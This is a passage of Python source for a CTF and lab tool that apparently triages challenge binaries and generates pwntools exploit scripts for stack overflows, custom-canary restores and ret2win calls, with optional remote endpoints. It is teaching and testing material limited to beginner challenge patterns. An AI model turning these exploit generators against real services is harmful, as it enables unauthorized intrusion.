def infer_i386_win_arguments(binary: Path, symbol: str) -> list[int]:
    """Read simple immediate argument checks in a 32-bit success function."""
    disasm = run_tool(["objdump", "-d", "-Mintel", str(binary)])
    match = re.search(rf"(?ms)^[0-9a-fA-F]+ <{re.escape(symbol)}>:\n(.*?)(?=^[0-9a-fA-F]+ <|\Z)", disasm)
    if not match:
        return []
    checks: dict[int, int] = {}
    for line in match.group(1).splitlines():
        found = re.search(r"cmp\s+DWORD PTR \[ebp\+0x([0-9a-fA-F]+)\],\s*(0x[0-9a-fA-F]+|[0-9]+)", line)
        if found:
            slot, raw_value = found.groups()
            slot_offset = int(slot, 16)
            if slot_offset >= 8 and (slot_offset - 8) % 4 == 0 and slot_offset < 40:
                checks[slot_offset] = int(raw_value, 0)
    if not checks:
        return []
    if sorted(checks) != list(range(8, max(checks) + 1, 4)):
        raise RuntimeError("success function has non-contiguous i386 argument checks; refusing to guess")
    return [checks[offset] for offset in sorted(checks)]


def sigsegv_argument_overflow_plan(source: Path, binary: Path) -> dict | None:
    """Recognize beginner argv overflows whose SIGSEGV handler is the intended success path."""
    try:
        text = source.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return None
    code = re.sub(r"/\*.*?\*/|//[^\n]*", " ", text, flags=re.S)
    compact = re.sub(r"\s+", "", code)
    required = ("sigsegv_handler", "signal(SIGSEGV,sigsegv_handler)", "strcpy(buf,input)", "vuln(argv[1])")
    if not all(item in compact for item in required):
        return None
    buffer_match = re.search(r"char\s+buf\s*\[\s*(\d+)\s*\]", code)
    if not buffer_match:
        return None
    info, _ = analyze(binary)
    if info["canary"]:
        raise RuntimeError("compiler stack canary detected; refusing a crash-trigger candidate")
    if "X86-64" not in info["arch"] and "80386" not in info["arch"] and "i386" not in info["arch"].lower():
        raise RuntimeError(f"argv overflow helper supports i386/x86-64 only (found {info['arch']})")
    buffer_size = int(buffer_match.group(1))
    input_length = min(4096, max(128, buffer_size * 8))
    if buffer_size >= input_length:
        raise RuntimeError("buffer size is too large for the bounded crash-trigger payload")
    return {"buffer_size": buffer_size, "input_length": input_length}


def sigsegv_argument_overflow_script(binary: Path, plan: dict, cwd: Path) -> str:
    return f'''#!/usr/bin/env python3
"""Local-only argv overflow for an authorized challenge with an explicit SIGSEGV flag handler."""
import os
from pwn import *

context.os = "linux"
BINARY = {str(binary)!r}
LOCAL_CWD = {str(cwd)!r}
INPUT_LENGTH = {plan["input_length"]}

os.chdir(LOCAL_CWD)
io = process([BINARY, b"A" * INPUT_LENGTH])
result = io.recvall(timeout=3)
print(result.decode("latin-1", errors="replace"), end="")
if b"{{" not in result or b"}}" not in result:
    print("No flag-shaped marker observed; inspect the crash, input length, and handler conditions.")
'''


def canary_file_overwrite_plan(source: Path, binary: Path) -> dict | None:
    """Plan the known-file canary challenge pattern without guessing random guards."""
    try:
        text = source.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return None
    code = re.sub(r"/\*.*?\*/|//[^\n]*", " ", text, flags=re.S)
    required = ("global_canary", "read_canary", "memcmp(canary,global_canary", "read(0,buf,count)")
    if not all(item in re.sub(r"\s+", "", code) for item in required):
        return None
    size_match = re.search(r"#\s*define\s+CANARY_SIZE\s+(\d+)", code)
    buffer_match = re.search(r"#\s*define\s+BUFSIZE\s+(\d+)", code)
    if not size_match or not buffer_match:
        return None
    canary_size, declared_buffer_size = int(size_match.group(1)), int(buffer_match.group(1))
    if not 1 <= canary_size <= 16 or not 8 <= declared_buffer_size <= 4096:
        raise RuntimeError("known-file canary fixture has unsupported buffer/canary dimensions")
    canary_path = source.parent / "canary.txt"
    if canary_path.is_symlink() or not canary_path.is_file():
        raise RuntimeError("this canary-bypass helper requires an adjacent regular canary.txt file")
    canary = canary_path.read_bytes()[:canary_size]
    if len(canary) != canary_size:
        raise RuntimeError("canary.txt is shorter than the source's CANARY_SIZE")
    info, _ = analyze(binary)
    if info["canary"]:
        raise RuntimeError("compiler stack protector is also enabled; its random TLS guard is not this file canary")
    if "X86-64" in info["arch"]:
        frame_register, word_size, arch_name = "rbp", 8, "amd64"
    elif "80386" in info["arch"] or "i386" in info["arch"].lower():
        frame_register, word_size, arch_name = "ebp", 4, "i386"
    else:
        raise RuntimeError(f"known-file canary helper supports i386/x86-64 only (found {info['arch']})")
    disasm = run_tool(["objdump", "-d", "-Mintel", str(binary)])
    function_match = re.search(r"(?ms)^[0-9a-fA-F]+ <vuln>:\n(.*?)(?=^[0-9a-fA-F]+ <|\Z)", disasm)
    if not function_match:
        raise RuntimeError("could not locate vuln() in challenge disassembly")
    lines = function_match.group(1).splitlines()
    canary_disp = None
    for index, line in enumerate(lines):
        if "<memcmp@plt>" not in line:
            continue
        for previous in reversed(lines[max(0, index - 8):index]):
            found = re.search(rf"lea\s+\w+,\s*\[{frame_register}-0x([0-9a-fA-F]+)\]", previous)
            if found:
                canary_disp = int(found.group(1), 16)
                break
        if canary_disp is not None:
            break
    if canary_disp is None:
        raise RuntimeError("could not derive the local guard slot passed to memcmp")
    buffer_disp = None
    for index, line in enumerate(lines):
        if "<read@plt>" not in line:
            continue
        window = lines[max(0, index - 12):index]
        candidates = []
        for previous in window:
            found = re.search(rf"lea\s+\w+,\s*\[{frame_register}-0x([0-9a-fA-F]+)\]", previous)
            if found:
                candidates.append(int(found.group(1), 16))
        for candidate in reversed(candidates):
            gap = candidate - canary_disp
            if declared_buffer_size <= gap <= declared_buffer_size + 32:
                buffer_disp = candidate
                break
        if buffer_disp is not None:
            break
    if buffer_disp is None:
        raise RuntimeError("could not associate read() destination with the buffer adjacent to the local canary")
    canary_offset = buffer_disp - canary_disp
    return_offset = buffer_disp + word_size
    if canary_offset < declared_buffer_size or canary_offset + canary_size > return_offset - word_size:
        raise RuntimeError("derived local canary/return-address layout is inconsistent")
    nm = run_tool(["nm", "-n", str(binary)])
    wins = [(name, int(address, 16)) for address, _kind, name in
            (line.split(maxsplit=2) for line in nm.splitlines() if len(line.split(maxsplit=2)) == 3)
            if WIN_HINT.search(name) and _kind in {"T", "t"}]
    if not wins:
        raise RuntimeError("no success-named function found for known-file canary challenge")
    wins.sort(key=lambda item: (item[0].lower() not in {"win", "ret2win", "print_flag", "get_flag"}, item[0]))
    return {"arch": arch_name, "canary": canary.hex(), "canary_offset": canary_offset,
            "return_offset": return_offset, "win_addr": wins[0][1], "symbol": wins[0][0]}


def known_file_canary_script(binary: Path, plan: dict, host: str, port: int, cwd: Path) -> str:
    packer = "p32" if plan["arch"] == "i386" else "p64"
    return f'''#!/usr/bin/env python3
"""Known-file canary CTF helper. This only handles a challenge guard disclosed in canary.txt."""
import os
import sys
from pwn import *

context.arch = {plan["arch"]!r}
context.os = "linux"
BINARY = {str(binary)!r}
LOCAL_CWD = {str(cwd)!r}
HOST = {host!r}
PORT = {port}
CANARY = bytes.fromhex({plan["canary"]!r})
CANARY_OFFSET = {plan["canary_offset"]}
RETURN_OFFSET = {plan["return_offset"]}
WIN = {plan["win_addr"]:#x}  # {plan["symbol"]}

def connect_remote(host, port):
    if not host or any(char.isspace() or ord(char) < 33 or ord(char) == 127 for char in host):
        raise SystemExit("HOST must be non-empty and contain no whitespace/control characters")
    try:
        port = int(port)
    except (TypeError, ValueError):
        raise SystemExit("PORT must be an integer from 1 to 65535")
    if not 1 <= port <= 65535:
        raise SystemExit("PORT must be an integer from 1 to 65535")
    return remote(host, port)

if len(sys.argv) not in (1, 3):
    raise SystemExit(f"Usage: {{sys.argv[0]}} [HOST PORT]")
if len(sys.argv) == 3:
    io = connect_remote(sys.argv[1], sys.argv[2])
elif HOST and PORT:
    io = connect_remote(HOST, PORT)
else:
    os.chdir(LOCAL_CWD)
    io = process(BINARY)

io.recvuntil(b"\\n> ")
payload = (b"A" * CANARY_OFFSET + CANARY
           + b"B" * (RETURN_OFFSET - CANARY_OFFSET - len(CANARY))
           + {packer}(WIN))
io.sendline(str(len(payload)).encode())
io.recvuntil(b"Input> ")
io.send(payload)
result = io.recvall(timeout=3)
print(result.decode("latin-1", errors="replace"), end="")
'''


def solve_target(target_value: str, output_value: str, remote: tuple[str, int] | None = None,
                 binary_value: str | None = None, force: bool = False, strategy: str = "auto") -> tuple[Path, Path, int | None, int | None, str]:
    """Build/inspect a local challenge and select a supported exploit helper."""
    target = Path(target_value).expanduser().resolve()
    if not target.is_file():
        raise ValueError("challenge source/binary does not exist")
    output = Path(os.path.abspath(Path(output_value).expanduser()))
    output_real = output.resolve(strict=False)
    protected_paths = {target}
    if binary_value:
        protected_paths.add(Path(binary_value).expanduser().resolve())
    if output_real in protected_paths:
        raise ValueError("output path must not overwrite the challenge source or binary")
    output.parent.mkdir(parents=True, exist_ok=True)
    if output.is_symlink():
        raise ValueError(f"refusing to write through symlink: {output}")
    if output.exists() and not force:
        raise FileExistsError(f"output exists: {output} (choose another path or pass --force)")
    if binary_value:
        binary = checked_binary(binary_value)
    elif target.suffix.lower() == ".c":
        if not shutil.which("gcc"):
            raise RuntimeError("gcc is required to build the supplied C source (or pass --binary)")
        digest_state = hashlib.sha256()
        with target.open("rb") as source_stream:
            for chunk in iter(lambda: source_stream.read(1024 * 1024), b""):
                digest_state.update(chunk)
        digest = digest_state.hexdigest()[:12]
        safe_stem = re.sub(r"[^A-Za-z0-9_.-]+", "_", target.stem)[:48] or "challenge"
        build_dir = output.parent / ".binerio-build"
        if build_dir.is_symlink():
            raise ValueError(f"refusing to use symlink build directory: {build_dir}")
        build_dir.mkdir(parents=True, exist_ok=True)
        binary = build_dir / f"{safe_stem}-{digest}.elf"
        fd, temp_name = tempfile.mkstemp(prefix=f".{safe_stem}-", suffix=".elf", dir=str(build_dir))
        os.close(fd)
        temp_binary = Path(temp_name)
        try:
            cmd = ["gcc", "-O0", "-g", "-fno-stack-protector", "-fno-pie", "-no-pie",
                   "-Wno-implicit-function-declaration", "-o", str(temp_binary), str(target)]
            try:
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=30, check=False)
            except subprocess.TimeoutExpired as exc:
                raise RuntimeError("compiling the challenge exceeded the 30-second limit") from exc
            if proc.returncode:
                detail = (proc.stderr or proc.stdout).strip()[-1500:]
                raise RuntimeError(f"compile failed: {detail}")
            os.replace(temp_binary, binary)
        finally:
            try:
                temp_binary.unlink()
            except FileNotFoundError:
                pass
    else:
        binary = checked_binary(binary_value or str(target))
    if output_real == binary.resolve():
        raise ValueError("output script path must not overwrite the analyzed ELF")
    if strategy not in {"auto", "ret2win", "fmtstr", "symbolic"}:
        raise ValueError("strategy must be auto, ret2win, fmtstr, or symbolic")
    format_sink = detect_format_string_sink(target) if target.suffix.lower() == ".c" else None
    host = remote[0] if remote else ""
    port = remote[1] if remote else 0
    local_cwd = target.parent if target.suffix.lower() == ".c" else binary.parent
    if strategy == "auto" and target.suffix.lower() == ".c":
        argv_plan = sigsegv_argument_overflow_plan(target, binary)
        if argv_plan:
            if remote:
                raise RuntimeError("the SIGSEGV argv challenge uses a local process argument, not an nc-style TCP input")
            script = sigsegv_argument_overflow_script(binary, argv_plan, target.parent)
            write_output(output, script, executable=True, force=force)
            return target, output, None, None, (
                f"argv overflow -> explicit SIGSEGV flag handler "
                f"({argv_plan['buffer_size']}-byte buffer, {argv_plan['input_length']}-byte argument)"
            )
        canary_plan = canary_file_overwrite_plan(target, binary)
        if canary_plan:
            script = known_file_canary_script(binary, canary_plan, host, port, target.parent)
            write_output(output, script, executable=True, force=force)
            return target, output, None, None, (
                f"known-file canary restore + ret2win "
                f"(buffer offset {canary_plan['canary_offset']}, return offset {canary_plan['return_offset']})"
            )
        staged_plan = multistage_heap_fsb_plan(target, binary)
        if staged_plan:
            script = multistage_heap_fsb_script(binary, staged_plan, host, port, target.parent)
            write_output(output, script, executable=True, force=force)
            return target, output, None, None, (
                f"staged heap-pointer format-string solver "
                f"(heap leak %{staged_plan['heap_arg']}$p, stack leak %{staged_plan['q3_arg']}$p)"
            )
    if strategy == "symbolic":
        payload, target_symbol = symbolic_payload(binary)
        write_output(output, symbolic_exploit_script(binary, payload, target_symbol, host, port, local_cwd), force=force)
        return target, output, None, None, f"symbolic input -> {target_symbol}"
    if strategy == "fmtstr":
        info, _ = analyze(binary)
        if "X86-64" not in info["arch"]:
            raise RuntimeError("format leak helper currently supports x86-64 targets only")
        write_format_probe(binary, output, remote, force, local_cwd)
        return target, output, None, None, f"format-string leak probe ({format_sink or 'printf candidate'})"
    try:
        offset, win_addr, symbol = find_ret2win(binary)
    except RuntimeError as ret_error:
        if strategy == "auto":
            try:
                data_offset, data_value, data_width, data_function, data_arch = find_stack_value_overwrite(binary)
            except RuntimeError:
                pass
            else:
                shell_command = has_system_shell(binary)
                data_script = stack_value_exploit_script(
                    binary, data_offset, data_value, data_width, data_arch, host, port,
                    auto_shell_command=shell_command, cwd=local_cwd,
                )
                write_output(output, data_script, force=force)
                strategy_name = f"stack-value overwrite candidate ({data_function}, {data_width}-byte value)"
                if shell_command:
                    strategy_name += " + detected shell flag-read command"
                return target, output, data_offset, data_value, strategy_name
            info, _ = analyze(binary)
            printf_candidate = bool({"printf", "__printf_chk"} & set(info["imports"]))
            if "X86-64" in info["arch"] and (format_sink or printf_candidate):
                write_format_probe(binary, output, remote, force, local_cwd)
                evidence = format_sink or "printf-family import; verify input is a format string"
                return target, output, None, None, f"format-string leak probe ({evidence})"
            if tool_version("angr") != "not installed":
                try:
                    payload, target_symbol = symbolic_payload(binary)
                    write_output(output, symbolic_exploit_script(binary, payload, target_symbol, host, port, local_cwd), force=force)
                    return target, output, None, None, f"symbolic input -> {target_symbol}"
                except RuntimeError as symbolic_error:
                    raise RuntimeError(f"{ret_error}; symbolic fallback: {symbolic_error}") from symbolic_error
        raise ret_error
    info, _ = analyze(binary)
    if "X86-64" in info["arch"]:
        arch_name, packer = "amd64", "p64"
        win_args: list[int] = []
    elif "80386" in info["arch"] or "i386" in info["arch"].lower():
        arch_name, packer = "i386", "p32"
        win_args = infer_i386_win_arguments(binary, symbol)
    else:
        raise RuntimeError(f"ret2win script generation supports i386/x86-64 only (found {info['arch']})")
    content = f'''#!/usr/bin/env python3
"""Generated for an authorized CTF/lab: stack overwrite -> success function.
Assumes a matching non-PIE target. i386 constant function arguments are inferred when present.
Usage: python3 {output.name} [HOST PORT]  # remote if configured/arguments supplied
       python3 {output.name}               # local process otherwise
"""
import os
import sys
from pwn import *

context.arch = {arch_name!r}
context.os = "linux"
BINARY = {str(binary)!r}
LOCAL_CWD = {str(local_cwd)!r}
HOST = {host!r}
PORT = {port}
OFFSET = {offset}
WIN = {win_addr:#x}  # {symbol}
WIN_ARGS = {win_args!r}

def connect_remote(host, port):
    if not host or any(char.isspace() or ord(char) < 33 or ord(char) == 127 for char in host):
        raise SystemExit("HOST must be non-empty and contain no whitespace/control characters")
    try:
        port = int(port)
    except (TypeError, ValueError):
        raise SystemExit("PORT must be an integer from 1 to 65535")
    if not 1 <= port <= 65535:
        raise SystemExit("PORT must be an integer from 1 to 65535")
    return remote(host, port)

if len(sys.argv) not in (1, 3):
    raise SystemExit(f"Usage: {{sys.argv[0]}} [HOST PORT]")
if len(sys.argv) == 3:
    io = connect_remote(sys.argv[1], sys.argv[2])
elif HOST and PORT:
    io = connect_remote(HOST, PORT)
else:
    os.chdir(LOCAL_CWD)
    io = process(BINARY)

payload = b"A" * OFFSET + {packer}(WIN)
if WIN_ARGS:
    payload += p32(0) + b"".join(p32(value) for value in WIN_ARGS)
io.sendline(payload)
io.interactive()
'''
    write_output(output, content, executable=True, force=force)
    return target, output, offset, win_addr, symbol


def solve_source(source_value: str, output_value: str, remote: tuple[str, int] | None = None,
                 binary_value: str | None = None) -> tuple[Path, Path, int | None, int | None, str]:
    """Backwards-compatible alias for solving a C source file."""
    source = Path(source_value).expanduser()
    if source.suffix.lower() != ".c":
        raise ValueError("solve_source expects a .c file")
    return solve_target(source_value, output_value, remote, binary_value)


def show_tools() -> None:
    print(color("\n  TOOLCHAIN READINESS", RED))
    for tool in ("python3", "gcc", "readelf", "file", "checksec", "gdb", "pwntools", "angr", "ROPgadget", "ropper", "objdump"):
        version = tool_version(tool)
        print(f"  {'●' if version != 'not installed' else '○'} {tool:12} {version}")
    print("\n  Lean mode: Python stdlib + binutils are enough for triage; no model/GPU required.")
    print("  Optional: install pwntools separately for your own authorized local labs.")


MAIN_MENU = [
    ("AUTO SOLVE", "Generate a bounded candidate for a supplied local source/ELF."),
    ("ANALYZE ELF", "Review ELF architecture, mitigations, imports, and likely entry points."),
    ("PWN PLAYBOOKS", "Browse researched Python patterns for overflow, ret2win, format strings, and protections."),
    ("TOOLCHAIN", "Check the local compiler, binutils, pwntools, and optional analysis tools."),
    ("SCAFFOLD", "Write a local-only pwntools starter with manual TODOs."),
    ("LEARNING MAP", "See the recommended progression and supported technique boundaries."),
    ("INSTALL / QUICK START", "See exactly which launcher to run and which files are optional."),
    ("QUIT", "Leave the Binerio workspace."),
]

PLAYBOOK_MENU = [
    ("BASIC BUFFER OVERFLOW", "argv crash-handler overflow vs. stack overwrite: these are different exploit paths."),
    ("RET2WIN + NX", "Measure the saved-return offset, pack the existing win() address, and respect the ABI."),
    ("FORMAT-STRING LEAK", "Probe positional arguments with read-only %p and decode words in little-endian order."),
    ("PROTECTIONS", "Interpret NX, compiler canaries, PIE, and RELRO; a mitigation report is not an exploit."),
    ("CUSTOM CANARY", "The picoCTF-style canary.txt guard is not a random compiler TLS stack canary."),
    ("BACK", "Return to the main workspace."),
]

PLAYBOOK_DETAILS = [
    "Basic BOF: Buffer Overflow 0 passes argv[1] to strcpy and intentionally prints the flag in a SIGSEGV handler. The local helper triggers that path; it does not use TCP. Other BOFs may need an offset and control-flow target.",
    "Ret2win: the researched pwntools pattern is padding + p32/p64(win). Buffer Overflow 2 adds cdecl arguments; NX blocks injected stack code but not calling existing executable code. Verify offsets and symbols against the exact ELF.",
    "Format String 1 is a read leak: positional %N$p/%N$lx probes expose words that can be unpacked little-endian. Binerio scans a bounded set with %p only; it deliberately does not use %n writes.",
    "NX marks the stack non-executable; canary protects selected stack frames; PIE randomizes code addresses; RELRO hardens relocation tables. Binerio detects/explains these and only generates narrow patterns. It does not bypass generic TLS canaries or PIE.",
    "For the supported challenge-specific helper, canary.txt discloses a custom four-byte guard used by application code. Restoring it is not a general stack-canary bypass; compiler TLS canaries remain detected/refused.",
]


def _plain_line(text: str, width: int) -> str:
    text = text.expandtabs(4)
    return text[:width].ljust(width)


def render_tui(selected: int, options: list[tuple[str, str]] | None = None,
               title: str = "MAIN WORKSPACE") -> None:
    """Draw a width-aligned, terminal-size-aware Minstrel workspace screen."""
    options = MAIN_MENU if options is None else options
    columns, rows = shutil.get_terminal_size((80, 24))
    width = min(max(columns, 40), 100)
    inner = width - 4
    border_line = "─" * inner

    def box_line(text: str, code: str | None = None) -> None:
        padded = _plain_line(text, inner)
        body = color(padded, code) if code else padded
        print(color("  │", DARK_RED) + body + color("│", DARK_RED))

    print("\033[2J\033[H", end="")
    print(color("  ┌" + border_line + "┐", DARK_RED))
    if rows >= 27:
        box_line("       ███╗   ███╗██╗███╗   ██╗███████╗████████╗", RED)
        box_line("       MINSTREL Binerio  /  LOCAL-FIRST PWN WORKSPACE", RED)
    else:
        box_line("  MINSTREL Binerio  /  LOCAL-FIRST PWN WORKSPACE", RED)

    try:
        from importlib.util import find_spec
        pwn_status = "pwntools ready" if find_spec("pwn") else "pwntools optional"
    except (ImportError, ValueError):
        pwn_status = "pwntools optional"
    gcc_status = "gcc ready" if shutil.which("gcc") else "gcc missing"
    binutils_status = "readelf ready" if shutil.which("readelf") else "readelf missing"
    status = f"{gcc_status}  |  {binutils_status}  |  {pwn_status}"

    if rows >= 22:
        print(color("  ├" + border_line + "┤", DARK_RED))
        box_line(f"  {title}  ·  v{VERSION}  ·  Python {sys.version_info.major}.{sys.version_info.minor}", RED)
        box_line("  TOOLCHAIN  " + status, GREEN if shutil.which("gcc") and shutil.which("readelf") else YELLOW)
        print(color("  ├" + border_line + "┤", DARK_RED))
        box_line("  MENU OPTIONS")
    else:
        box_line(f"  {title} · v{VERSION} · {status}", RED)
        print(color("  ├" + border_line + "┤", DARK_RED))

    for index, (label, _description) in enumerate(options):
        marker = "▶" if index == selected else " "
        menu_text = f"  {marker} [{index + 1:02d}]  {label}"
        menu_row = _plain_line(menu_text, inner)
        row_color = "\033[48;5;52;1;97m" if index == selected else GRAY
        print(color("  │", DARK_RED) + color(menu_row, row_color) + color("│", DARK_RED))

    if rows >= 22:
        print(color("  ├" + border_line + "┤", DARK_RED))
    description = options[selected][1] if options and 0 <= selected < len(options) else ""
    description_width = max(12, inner - 10)
    wrapped = textwrap.wrap(description, width=description_width) or [""]
    max_description_lines = 2 if rows >= 22 else (1 if rows >= 18 else 0)
    if max_description_lines:
        if len(wrapped) > max_description_lines:
            wrapped = wrapped[:max_description_lines]
            wrapped[-1] = textwrap.shorten(wrapped[-1], width=description_width, placeholder="…")
        for line in wrapped:
            box_line("  INFO  " + line, CYAN)
        print(color("  ├" + border_line + "┤", DARK_RED))
    controls = "  NAVIGATION  ↑/↓ or j/k · number select · ENTER open · q/Esc back"
    box_line(controls)
    print(color("  └" + border_line + "┘", DARK_RED))
def _read_tui_key(fd: int) -> str | None:
    """Read one terminal key, including complete CSI/SS3 arrow-key sequences.

    ``None`` is an isolated Escape (back); ``""`` means EOF. Escape-prefixed
    keys can arrive in separate reads, especially in SSH/browser terminals, so
    do not assume the full sequence is already queued after the ESC byte.
    """
    import select

    first = os.read(fd, 1)
    if not first:
        return ""
    if first != b"\x1b":
        return first.decode("latin1")

    # An isolated Escape is the back key. Give remote/slow terminals time to
    # deliver the rest of an arrow sequence before deciding it was standalone.
    ready, _, _ = select.select([fd], [], [], 0.35)
    if not ready:
        return None
    prefix = os.read(fd, 1)
    if prefix == b"[":
        sequence = bytearray()
        while len(sequence) < 32:
            ready, _, _ = select.select([fd], [], [], 0.12)
            if not ready:
                break
            char = os.read(fd, 1)
            if not char:
                break
            sequence.extend(char)
            # ECMA-48 CSI final bytes are in 0x40..0x7e.
            if 0x40 <= char[0] <= 0x7e:
                break
        final = bytes(sequence[-1:])
        if final in (b"A", b"B", b"C", b"D", b"H", b"F"):
            return {b"A": "UP", b"B": "DOWN", b"C": "RIGHT", b"D": "LEFT",
                    b"H": "HOME", b"F": "END"}[final]
        return "UNKNOWN"
    if prefix == b"O":
        ready, _, _ = select.select([fd], [], [], 0.12)
        if ready:
            char = os.read(fd, 1)
            return {b"A": "UP", b"B": "DOWN", b"C": "RIGHT", b"D": "LEFT",
                    b"H": "HOME", b"F": "END"}.get(char, "UNKNOWN")
        return "UNKNOWN"
    return "UNKNOWN"


def select_tui_option(options: list[tuple[str, str]], title: str) -> int | None:
    """Return a zero-based menu choice; None means back/quit."""
    if not options:
        return None
    if not (sys.stdin.isatty() and sys.stdout.isatty()):
        while True:
            print(f"\n{title}")
            for index, (label, _description) in enumerate(options, 1):
                print(f"  {index}. {label}")
            try:
                choice = input("Select number (q to go back) > ").strip().lower()
            except EOFError:
                return None
            if choice in {"q", "quit", "back", ""}:
                return None
            if choice.isdigit() and 1 <= int(choice) <= len(options):
                return int(choice) - 1
            print("Invalid selection; choose one of the listed numbers.")

    import termios
    import tty

    fd = sys.stdin.fileno()
    original = termios.tcgetattr(fd)
    selected = 0
    try:
        sys.stdout.write("\033[?1049h\033[?25l")
        tty.setcbreak(fd)
        while True:
            render_tui(selected, options, title)
            key = _read_tui_key(fd)
            if key in ("", None):
                return None
            if key in ("UP", "k", "K"):
                selected = (selected - 1) % len(options)
            elif key in ("DOWN", "j", "J"):
                selected = (selected + 1) % len(options)
            elif key == "HOME":
                selected = 0
            elif key == "END":
                selected = len(options) - 1
            elif key in ("q", "Q", "\x03"):
                return None
            elif key in ("\r", "\n", " "):
                return selected
            elif len(key) == 1 and "0" <= key <= "9" and 1 <= int(key) <= len(options):
                return int(key) - 1
    finally:
        termios.tcsetattr(fd, termios.TCSADRAIN, original)
        sys.stdout.write("\033[?25h\033[?1049l")
        sys.stdout.flush()
def _pause_after_action() -> None:
    if sys.stdin.isatty():
        try:
            input("\nPress Enter to return to Binerio...")
        except EOFError:
            pass


def _show_playbook(index: int) -> None:
    print(color(f"\n  {PLAYBOOK_MENU[index][0]}", RED))
    print("  " + "─" * 68)
    print(PLAYBOOK_DETAILS[index])
    print("\n  Full researched Python examples: minstrel-binerio/RESEARCH.md")
    _pause_after_action()


def _playbook_menu() -> None:
    while True:
        choice = select_tui_option(PLAYBOOK_MENU, "PWN PLAYBOOKS / RESEARCHED PATTERNS")
        if choice is None or choice == len(PLAYBOOK_MENU) - 1:
            return
        _show_playbook(choice)


def tui_action(choice: str) -> None:
    if choice == "1":
        target = input("Challenge .c / ELF path > ").strip()
        endpoint = input("Authorized endpoint HOST:PORT [blank=local] > ").strip()
        output = input("Generated script [./exploit.py] > ").strip() or "./exploit.py"
        force = Path(output).expanduser().exists() and input("Output exists. Replace it? [y/N] > ").strip().lower() == "y"
        exact_binary = input("Exact challenge ELF override [blank=auto] > ").strip() or None
        remote = None
        if endpoint:
            try:
                host, port_text = endpoint.rsplit(":", 1)
                remote = validated_endpoint(host, port_text)
            except ValueError as exc:
                raise ValueError("Endpoint must be HOST:PORT with a valid TCP port") from exc
        _, generated, offset, address, strategy = solve_target(target, output, remote, exact_binary, force)
        print(color(f"\n  Generated: {generated}", GREEN))
        print(f"  Strategy: {strategy}")
        if offset is not None:
            print(f"  Candidate: offset {offset} → {address:#x}")
        if strategy.startswith("argv overflow"):
            print("  Local argv helper only; it is not a network client.")
        _pause_after_action()
    elif choice == "2":
        binary = checked_binary(input("Local ELF path > ").strip())
        info, vulns = analyze(binary)
        print_report(binary, info, vulns)
        _pause_after_action()
    elif choice == "3":
        _playbook_menu()
    elif choice == "4":
        show_tools()
        _pause_after_action()
    elif choice == "5":
        binary = checked_binary(input("Local ELF path > ").strip())
        output = Path(input("Output [./solve_local.py] > ").strip() or "./solve_local.py").expanduser()
        force = output.exists() and input("Output exists. Replace it? [y/N] > ").strip().lower() == "y"
        write_scaffold(binary, output, force=force)
        print(color(f"Wrote {output}; placeholders still need manual work.", GREEN))
        _pause_after_action()
    elif choice == "6":
        print("\nPWN learning route")
        print("  1. Foundations: C memory layout, ELF, ABI, GDB, pwntools")
        print("  2. Intro BOF: argv crash paths, adjacent data, saved-return control")
        print("  3. Mitigations: NX, canaries, PIE/ASLR, RELRO")
        print("  4. Code reuse: ret2win → ret2libc/ROP → heap and specialized targets")
        print("  The exact challenge artifacts and runtime decide what applies.")
        _pause_after_action()
    elif choice == "7":
        print("\nINSTALL / QUICK START")
        print("  Run from repository root: ./minstrel-binerio/minstrel-binerio")
        print("  Optional PATH setup:     ./minstrel-binerio/setup-minstrel-binerio.sh")
        print("  Only the launcher is run. The .py file is its implementation.")
        print("  Pwntools is needed by generated exploit scripts; angr is optional.")
        print("  See minstrel-binerio/README.md → Install / run.")
        _pause_after_action()
    elif choice == "8":
        print(color("\n  Leaving Minstrel Binerio.", GREEN))


def tui() -> int:
    while True:
        choice = select_tui_option(MAIN_MENU, "MINSTREL Binerio · MAIN WORKSPACE")
        if choice is None or choice == 7:
            return 0
        try:
            tui_action(str(choice + 1))
        except EOFError:
            return 0
        except (ValueError, RuntimeError, OSError) as exc:
            print(color(f"\n  Error: {exc}", RED), file=sys.stderr)
            _pause_after_action()


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Local-first pwn challenge triage for authorized labs.")
    parser.add_argument("--version", action="version", version=f"Minstrel Binerio {VERSION}")
    sub = parser.add_subparsers(dest="command")
    a = sub.add_parser("analyze", help="inspect one local ELF and produce a mitigation/strategy report")
    a.add_argument("binary", help="path to a local ELF challenge binary")
    s = sub.add_parser("scaffold", help="write a local-only pwntools starter with TODO placeholders")
    s.add_argument("binary", help="path to a local ELF challenge binary")
    s.add_argument("-o", "--output", default="solve_local.py", help="output script path")
    s.add_argument("--force", action="store_true", help="replace an existing output script")
    solve = sub.add_parser("solve", help="generate a candidate exploit for supported local stack-overflow patterns")
    solve.add_argument("source", help="local authorized challenge source (.c) or ELF binary")
    solve.add_argument("-o", "--output", default="exploit.py", help="generated pwntools script")
    solve.add_argument("--force", action="store_true", help="replace an existing output script")
    solve.add_argument("--binary", help="use the exact provided challenge ELF instead of compiling source")
    solve.add_argument("--mode", choices=("auto", "ret2win", "fmtstr", "symbolic"), default="auto",
                       help="auto-select; fmtstr emits a read-only probe; symbolic uses optional angr")
    solve.add_argument("--remote", nargs=2, metavar=("HOST", "PORT"), help="embed the authorized CTF nc endpoint")
    sub.add_parser("tools", help="show optional tool availability")
    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    try:
        if args.command == "analyze":
            binary = checked_binary(args.binary)
            info, vulns = analyze(binary)
            print_report(binary, info, vulns)
        elif args.command == "scaffold":
            binary = checked_binary(args.binary)
            write_scaffold(binary, Path(args.output).expanduser(), force=args.force)
            print(f"Wrote local-only scaffold: {args.output} (placeholders; nothing executed)")
        elif args.command == "solve":
            endpoint = None
            if args.remote:
                endpoint = validated_endpoint(args.remote[0], args.remote[1])
            _, generated, offset, address, symbol = solve_target(args.source, args.output, endpoint, args.binary, args.force, args.mode)
            print(f"Generated: {generated}")
            if offset is None:
                print(f"Selected strategy: {symbol}")
                if symbol.startswith("format-string"):
                    print("The script uses only read-oriented %p probes; it does not use %n.")
                elif symbol.startswith("staged heap-pointer format-string"):
                    print("The script uses bounded read-only %p leaks, then follows the challenge's staged checks.")
                elif symbol.startswith("known-file canary"):
                    print("The local canary is restored only from the challenge's adjacent canary.txt; compiler TLS canaries remain unsupported.")
                elif symbol.startswith("argv overflow"):
